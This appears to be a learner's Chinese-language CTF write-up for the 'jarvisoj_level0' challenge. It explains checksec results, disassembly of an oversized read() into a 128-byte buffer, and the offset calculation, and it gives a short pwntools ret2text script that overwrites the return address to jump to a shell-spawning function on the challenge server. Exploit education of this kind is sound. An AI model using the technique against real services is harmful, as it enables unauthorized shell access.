# 阶段 A 第 3 题 `jarvisoj_level0` 笔记

> 做题日期：2026-12-02
> 文件：`jar`（ELF 64-bit，not stripped）
> flag：`CTF2{b65ae43e-c470-4a33-aecd-db68a70e3357}`

---

## 一、题目信息

```bash
python3 -c "from pwn import*; print(ELF('./jar').checksec())"
```

| 项 | 值 | 意味着 |
|---|---|---|
| RELRO | No RELRO | GOT 可写（本题用不上） |
| **Stack** | **No canary found** | 不用泄漏金丝雀 |
| NX | NX enabled | 不能执行栈上的代码 |
| **PIE** | **No PIE (0x400000)** | 地址固定，可以写死 |
| Stripped | No | 符号表还在，`nm` 能看到函数名 |

**结论：典型的 ret2text —— 覆盖返回地址，跳到程序里现成的函数。**

---

## 二、五步过程

### ① 体检
见上表。

### ② 找目标

```bash
nm jar | grep "U"        # ★ 只看未定义符号，等于"用了哪些库函数"
```

```
U read@GLIBC_2.2.5
U system@GLIBC_2.2.5
U write@GLIBC_2.2.5
```

```bash
nm jar | grep -i "t\|T"  # 看程序自己的函数
```

```
0000000000400596 T callsystem            ← ★ 目标
00000000004005a6 T vulnerable_function   ← 有洞的地方
00000000004005c6 T main
```

**函数名就是提示**：`callsystem` → 它调用 `system`；`vulnerable_function` → 它有漏洞。

### ③ 找入口

```bash
objdump -d jar | sed -n '/<vulnerable_function>:/,/^$/p'
```

```asm
4005a6 <vulnerable_function>:
  4005a6: push   %rbp
  4005a7: mov    %rsp,%rbp
  4005aa: add    $0xffffffffffffff80,%rsp   ← sub $0x80，栈帧 128 字节
  4005ae: lea    -0x80(%rbp),%rax           ← ★ buf = rbp - 0x80
  4005b2: mov    $0x200,%edx                ← ★ 第 3 个参数 = 512
  4005b7: mov    %rax,%rsi                  ← 第 2 个参数 = buf
  4005ba: mov    $0x0,%edi                  ← 第 1 个参数 = 0（stdin）
  4005bf: call   400470 <read@plt>          ← ★ 入口
  4005c4: leave
  4005c5: ret
```

**还原成 C：**

```c
void vulnerable_function(void)
{
    char buf[128];          // lea -0x80(%rbp)
    read(0, buf, 512);      // 128 的缓冲区，能灌 512 → 溢出 4 倍
}
```

### ④ 算偏移

```
buf 到 rbp        : 0x80 = 128
saved rbp         :          8
─────────────────────────────
偏移（buf→saved rip） = 136
```

### ⑤ 拼包

```python
payload = b"A" * 136 + p64(0x400596)
```

```
高地址
  ┌─────────────────┐
  │  0x400596       │ ← callsystem
  ├─────────────────┤  136
  │  A A A A A A A A│ ← saved rbp（被踩，无所谓）
  ├─────────────────┤  128
  │  A A ... (128个)│ ← buf
  └─────────────────┘
低地址
```

---

## 三、完整脚本

```python
from pwn import *

HOST = "平台给的地址"

p = remote(HOST, 9999, ssl=True, sni=HOST)

payload = b"A" * 136 + p64(0x400596)

p.sendline(payload)      # ★ 不等提示，直接发
sleep(0.5)
p.interactive()          # 进去之后敲 cat flag
```

---

## 四、为什么跳 `callsystem` 而不是 `vulnerable_function`

**判据：跳到这个函数之后，我能得到什么？**

| 函数 | 跑完发生什么 | 有什么用 |
|---|---|---|
| `vulnerable_function` | 再读一次输入，再返回 | **没有**，回到原点 |
| `callsystem` | `system("/bin/sh")` | **shell，flag 到手** |

> vuln 是**被你撬开的窗**，callsystem 是**保险柜**。
> 爬窗进屋是为了走到保险柜前，站在窗台上再撬一次窗没意义。

**候选目标只有三类：**

1. `system("/bin/sh")` —— 给 shell
2. 直接打印 flag 的函数（如 01 题的 `get_flag`）
3. `execve("/bin/sh", 0, 0)` —— 给 shell

**验证方法：反汇编目标函数，看它调了什么。**

```bash
objdump -d jar | sed -n '/<callsystem>:/,/^$/p'
strings -t x jar | grep -i sh
```

---

## 五、读汇编的方法（这题最重要的收获）

objdump 的三列：

```
4005ae:   48 8d 45 80        lea    -0x80(%rbp),%rax
└─────┘   └──────────┘       └───────────────────┘
  地址      机器码                     汇编
```

### x86-64 传参靠寄存器

| 第几个参数 | 寄存器 |
|---|---|
| 第 1 个 | **rdi**（edi 是低 32 位） |
| 第 2 个 | **rsi** |
| 第 3 个 | **rdx**（edx 是低 32 位） |
| 第 4 个 | rcx |
| 第 5 个 | r8 |
| 第 6 个 | r9 |

**汇编和 C 之间靠的就是「谁放进哪个寄存器」：**

```asm
mov  $0x0,%edi      →  read 的第 1 参数 = 0
lea  -0x80(%rbp),%rax
mov  %rax,%rsi      →  read 的第 2 参数 = rbp-0x80
mov  $0x200,%edx    →  read 的第 3 参数 = 512

等价于：  read(0, buf, 512)
```

### 三个要记住的读法

1. **`lea -X(%rbp),%reg`** → 局部变量的地址（它不是读内存，是算地址）
2. **`add $0xffffffffffffff80,%rsp`** = `sub $0x80,%rsp`（`ff` 开头的大数是负数补码）
3. **栈帧大小 ≠ buf 位置** —— 算偏移只认 `lea` 那行，不要用 `sub` 的数字

---

## 六、`read` 与 `gets` 的区别

| 函数 | 有长度参数吗 | 溢出要靠 |
|---|---|---|
| `gets(buf)` | **没有** | 只要能写就一直写 |
| `read(0, buf, 0x200)` | 有，但**给大了** | 出题人主动给足空间 |

这题 `read(0, buf, 0x200)` —— 128 的缓冲区读 512，**等于贴着脸喊「快来溢出我」**。

---

## 七、这题与 01 题的结构对比

| | 01 ret2win | 03 jarvisoj_level0 |
|---|---|---|
| 缓冲区 | `buf[18]`（实际占 32） | `buf[128]` |
| 偏移 | 32 + 8 = **40** | 128 + 8 = **136** |
| 输入函数 | `strcpy` | `read` |
| 目标 | `get_flag`（打印 FLAG） | `callsystem`（给 shell） |

**结构完全一样，只是数字变了。** 这说明这类题的模板只有一个。

---

## 八、三行总结

```
考点：read 读入长度大于缓冲区，覆盖 saved rip 跳 callsystem 拿 shell
卡在哪：不会从汇编里读出 buf 位置和读取长度
怎么想通：寄存器顺序 rdi/rsi/rdx 对应 read 的三个参数，lea 那行就是 buf
```

---

## 九、可复用的动作清单

```bash
# 1. 体检
python3 -c "from pwn import*; print(ELF('./xxx').checksec())"

# 2. 看用了哪些库函数（最快的第一步）
nm xxx | grep "U"

# 3. 看有没有现成的好函数
nm xxx | grep -i "t\|T"

# 4. 找入口
objdump -d xxx | sed -n '/<函数名>:/,/^$/p'

# 5. 找对齐垫子
objdump -d xxx | grep -w ret

# 6. 量偏移（gdb 交叉验证）
gdb -q ./xxx -ex "b *函数地址" -ex "run" -ex "p \$rbp" -ex "p &buf"
```
